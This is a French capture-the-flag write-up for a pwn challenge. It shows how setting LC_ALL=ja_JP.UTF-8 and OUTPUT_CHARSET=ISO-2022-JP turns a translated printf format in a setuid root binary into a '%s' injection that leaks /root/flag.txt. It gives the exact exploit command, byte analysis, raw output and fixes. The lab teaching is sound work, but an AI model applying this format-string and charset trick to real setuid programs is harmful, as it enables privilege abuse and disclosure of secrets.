# NDayResearcher — Pwn (docker)

- **ID :** 75
- **Catégorie :** pwn
- **Type :** docker (instance à lancer via l'API)
- **Hôte obtenu :** `4hxih4wsoqdkg5ywhu6pq7-pwn-ndayresearcher.instances.bsides.shellmates.club:443` (TLS)
- **Fichiers fournis :** `dist.zip` (`labtoken.c`, binaire `labtoken`)
- **Flag :** `shellmates{0utput_ch4rs3t_turn5_k4t4k4n4_1nt0_f0rm4t_str1ng5}`

## 1. Contexte et énoncé

> The patch is out. The advisory is public. The PoC isn't.
> Are you ready for your first n-day bug?

C'est un challenge « n-day » : on nous donne un binaire setuid root
(`labtoken`) et une machine de lab. Il faut lire `/root/flag.txt`.

L'instance Docker se lance avec l'API de la plateforme :

```bash
python3 ctfd_client.py POST /api/v1/container '{"challenge_id":75}'
python3 ctfd_client.py GET '/api/v1/docker_status?challenge_id=75'
```

La réponse donne un hôte et le port `443` en `conn_type: tcp`. On s'y connecte
en TLS avec le nom d'hôte en SNI :

```bash
openssl s_client -connect 4hxih4wsoqdkg5ywhu6pq7-pwn-ndayresearcher.instances.bsides.shellmates.club:443 \
  -quiet -servername 4hxih4wsoqdkg5ywhu6pq7-pwn-ndayresearcher.instances.bsides.shellmates.club
```

On tombe sur un shell Bash en tant qu'utilisateur `researcher` (uid 1001) :

```text
  n-day research lab  //  box: lab-07
  ------------------------------------------------------------
  A glibc advisory landed this morning (~/ADVISORY.txt).
  No public PoC yet. Prove this box is exploitable: read /root/flag.txt.
  ------------------------------------------------------------
researcher@challenge:~$ id
uid=1001(researcher) gid=1001(researcher) groups=1001(researcher)
```

## 2. Lire l'avis de sécurité

```bash
cat ~/ADVISORY.txt
```

L'avis (fictif dans le scénario du challenge) décrit **CVE-2026-136270** :

- produit : GNU C Library (glibc), versions 2.2 à 2.44 ;
- impact : escalade locale de privilèges ;
- cause : en mode d'exécution sécurisé (`AT_SECURE`, c'est-à-dire pour un
  programme setuid/setgid), glibc supprime de l'environnement les variables
  qui pourraient influencer le processus privilégié, **mais oublie
  `OUTPUT_CHARSET`** ;
- conséquence : un utilisateur local peut définir `OUTPUT_CHARSET` pour un
  programme setuid ; glibc l'honore et convertit les messages traduits
  (gettext) vers ce jeu de caractères avant de les retourner au programme ;
- les programmes qui passent ces messages traduits directement comme chaîne
  de format à `printf` peuvent alors se comporter anormalement.

Sur la box, la libc est bien une glibc 2.39 Ubuntu :

```text
ldd (Ubuntu GLIBC 2.39-0ubuntu8.9) 2.39
```

## 3. Étudier `labtoken` (setuid root)

Le binaire fourni correspond à `/usr/local/bin/labtoken`, qui est setuid root :

```text
-rwsr-xr-x 1 root root 16728 /usr/local/bin/labtoken
```

Son code source (`labtoken.c`) :

```c
#define _(s) gettext(s)
#define TOKEN_FILE "/root/flag.txt"

int main(int argc, char **argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  setlocale(LC_ALL, "");
  bindtextdomain("labtoken", "/usr/share/locale");
  textdomain("labtoken");
  ...
  if (!strcmp(argv[1], "status")) {
    char token[128] = {0};
    FILE *f = fopen(TOKEN_FILE, "r");
    if (!f) { perror("cannot read the lab token"); return 1; }
    if (!fgets(token, sizeof token, f)) token[0] = 0;
    fclose(f);
    token[strcspn(token, "\n")] = 0;

    // only ever show the first 8 characters
    printf(_("Lab token: %.8s******** (redacted)\n"), token);
    return 0;
  }
  ...
}
```

`labtoken status` lit donc `/root/flag.txt` grâce à ses droits root, mais
n'affiche normalement que les 8 premiers caractères :

```text
researcher@challenge:~$ labtoken status
Lab token: shellmat******** (redacted)
```

Le point crucial : la chaîne de format de `printf` **n'est pas une constante**,
c'est le résultat de `gettext(...)` / `dcgettext(...)`, donc d'une traduction
chargée depuis `/usr/share/locale`. Et gettext convertit cette traduction vers
le jeu de caractères désigné par `OUTPUT_CHARSET`.

## 4. Trouver le bon catalogue de traduction

On liste les catalogues installés pour ce domaine :

```text
/usr/share/locale/fr/LC_MESSAGES/labtoken.mo
/usr/share/locale/de/LC_MESSAGES/labtoken.mo
/usr/share/locale/ja/LC_MESSAGES/labtoken.mo
```

Les locales disponibles :

```text
$ locale -a
C
C.utf8
POSIX
ja_JP.UTF-8
```

Seule `ja_JP.UTF-8` est disponible en dehors de C/POSIX. En forçant cette
locale, on obtient la traduction japonaise :

```text
$ LC_ALL=ja_JP.UTF-8 labtoken status
トークン: shellmat********（伏せ字）
```

La chaîne traduite pour le message de status est donc :

```text
トークン: %.8s********（伏せ字）\n
```

On peut extraire le contenu du fichier `.mo` (format binaire gettext) et
vérifier la traduction exacte :

```text
msgid  : Lab token: %.8s******** (redacted)\n
msgstr : トークン: %.8s********（伏せ字）\n
```

## 5. L'astuce : ISO-2022-JP transforme 「トークン」 en format string

`OUTPUT_CHARSET` demande à gettext de convertir cette chaîne UTF-8 vers un
autre encodage. Essayons `ISO-2022-JP` :

```text
$ LC_ALL=ja_JP.UTF-8 OUTPUT_CHARSET=ISO-2022-JP labtoken status
```

Avec `iconv -f UTF-8 -t ISO-2022-JP` sur la chaîne traduite, on obtient les
octets suivants :

```text
1b 24 42 25 48 21 3c 25 2f 25 73 1b 28 42 3a 20 25 2e 38 73 ...
```

Décomposons les premiers caractères japonais 「トークン」 en ISO-2022-JP :

| Caractère | Octets JIS | Interprétation ASCII |
|---|---|---|
| ト | `25 48` | `%H` |
| ー | `21 3c` | `!<` |
| ク | `25 2f` | `%/` |
| ン | `25 73` | `%s` |

La séquence `ESC $ B` (`1b 24 42`) indique le passage en mode JIS, puis les
octets de 「トークン」 forment `%H!<%/` suivi de `%s`, puis `ESC ( B` revient
en ASCII pour `: %.8s********...`.

Ainsi, la chaîne de format reçue par `printf` n'est plus celle prévue par
l'auteur : elle contient un **`%s` supplémentaire** injecté par le choix
d'encodage.

Comportement de `printf` :

- `%H` et `%/` ne sont pas des conversions connues ; glibc les recopie
  littéralement (`%H`, `%/`). On les retrouve d'ailleurs tels quels dans la
  sortie.
- Le `%s` injecté consomme le **premier argument variadique** de `printf`,
  qui est justement `token` : le pointeur vers le contenu complet de
  `/root/flag.txt` ! Le programme affiche donc tout le secret, sans la
  troncature `%.8s`.
- Ensuite, le `%.8s` prévu par l'auteur cherche un argument suivant qui
  n'existe pas et affiche `(null)`.

## 6. Résultat exact

Commande :

```bash
LC_ALL=ja_JP.UTF-8 OUTPUT_CHARSET=ISO-2022-JP labtoken status
```

Sortie brute (les octets `ESC` sont affichés ici sous forme de texte pour la
lisibilité ; le script `solve.py` capture les octets réels) :

```text
\x1b$B%H!<%/shellmates{0utput_ch4rs3t_turn5_k4t4k4n4_1nt0_f0rm4t_str1ng5}\x1b(B: (null)********\x1b$B!JIz$;;z!K\x1b(B\n
```

Le `/` qui précède `shellmates` fait partie du `%/` (issu du caractère ク) et
n'appartient pas au flag. Le flag exact est :

```text
shellmates{0utput_ch4rs3t_turn5_k4t4k4n4_1nt0_f0rm4t_str1ng5}
```

L'exploit automatisé est dans `challenges/pwn/ndayresearcher/solve.py` : il se
connecte en TLS au shell de l'instance, envoie la commande, capture la sortie
brute (octets ESC compris) et extrait le flag par expression régulière.

```text
$ python3 solve.py
...
FLAG: shellmates{0utput_ch4rs3t_turn5_k4t4k4n4_1nt0_f0rm4t_str1ng5}
```

## 7. Pourquoi ça marche (et comment corriger)

1. **Mode sécurisé incomplet** : `AT_SECURE` retire beaucoup de variables
   d'environnement (ex. `LD_PRELOAD`), mais pas `OUTPUT_CHARSET` dans la
   version vulnérable. Un attaquant non privilégié contrôle donc un
   paramètre honoré par le programme setuid.
2. **Conversion de charset d'un message gettext** : `OUTPUT_CHARSET` force
   gettext à convertir la traduction. Un encodage comme ISO-2022-JP peut
   transformer des caractères non-ASCII en octets ASCII, dont des octets `%`
   (`0x25`). Le texte traduit peut ainsi devenir une chaîne de format
   dangereuse.
3. **Le programme utilise le résultat de gettext comme format `printf`** :
   `printf(_("... %.8s ..."), token)` au lieu de
   `printf("%s", _("..."))`. L'injection de `%s` détourne l'argument `token`
   et contourne la redaction qui n'était appliquée que par un format précis.

Le correctif attendu est double : ignorer `OUTPUT_CHARSET` en mode sécurisé
(côté glibc), et ne jamais passer une chaîne traduite comme format à
`printf` (côté application, utiliser `printf("%s", _("..."))`).

## 8. Pièges de débutant

- **Utiliser `LANG=ja.UTF-8` ou `LANGUAGE=fr`** : ces locales ne sont pas
  installées / ne correspondent pas à un nom valide (`ja.UTF-8` au lieu de
  `ja_JP.UTF-8`), et le programme retombe sur l'anglais. Il faut utiliser
  `LC_ALL=ja_JP.UTF-8`, qui est bien dans `locale -a`.
- **Regarder seulement la sortie par défaut `labtoken status`** : sans
  `OUTPUT_CHARSET`, la redaction fonctionne et on ne voit que `shellmat****`.
- **Oublier que `OUTPUT_CHARSET` s'applique à la conversion des messages
  gettext**, pas à la sortie du terminal : il faut un catalogue qui contient
  des caractères dont l'encodage cible produit les bons octets.
- **Se fier à l'affichage du terminal** : la sortie contient des séquences
  d'échappement (`ESC $ B`, `ESC ( B`) et des octets non-UTF-8 ; il vaut mieux
  capturer la sortie brute (par ex. en base64) avant de parser le flag, et ne
  pas inclure les parenthèses japonaises `（伏せ字）` ni le `/` du `%/`.
- **Croire que le binaire est vulnérable en lecture directe** : la faille
  n'est pas dans `labtoken.c` seul, mais dans l'interaction entre gettext,
  `OUTPUT_CHARSET` honoré en mode setuid et l'usage de la traduction comme
  format `printf`.

## 9. Fichiers produits

- `challenges/pwn/ndayresearcher/solve.py` — exploit TLS automatisé, testé contre l'instance distante
- `challenges/pwn/ndayresearcher/labtoken` — binaire extrait de `dist.zip`
- `challenges/pwn/ndayresearcher/labtoken.c` — source fourni
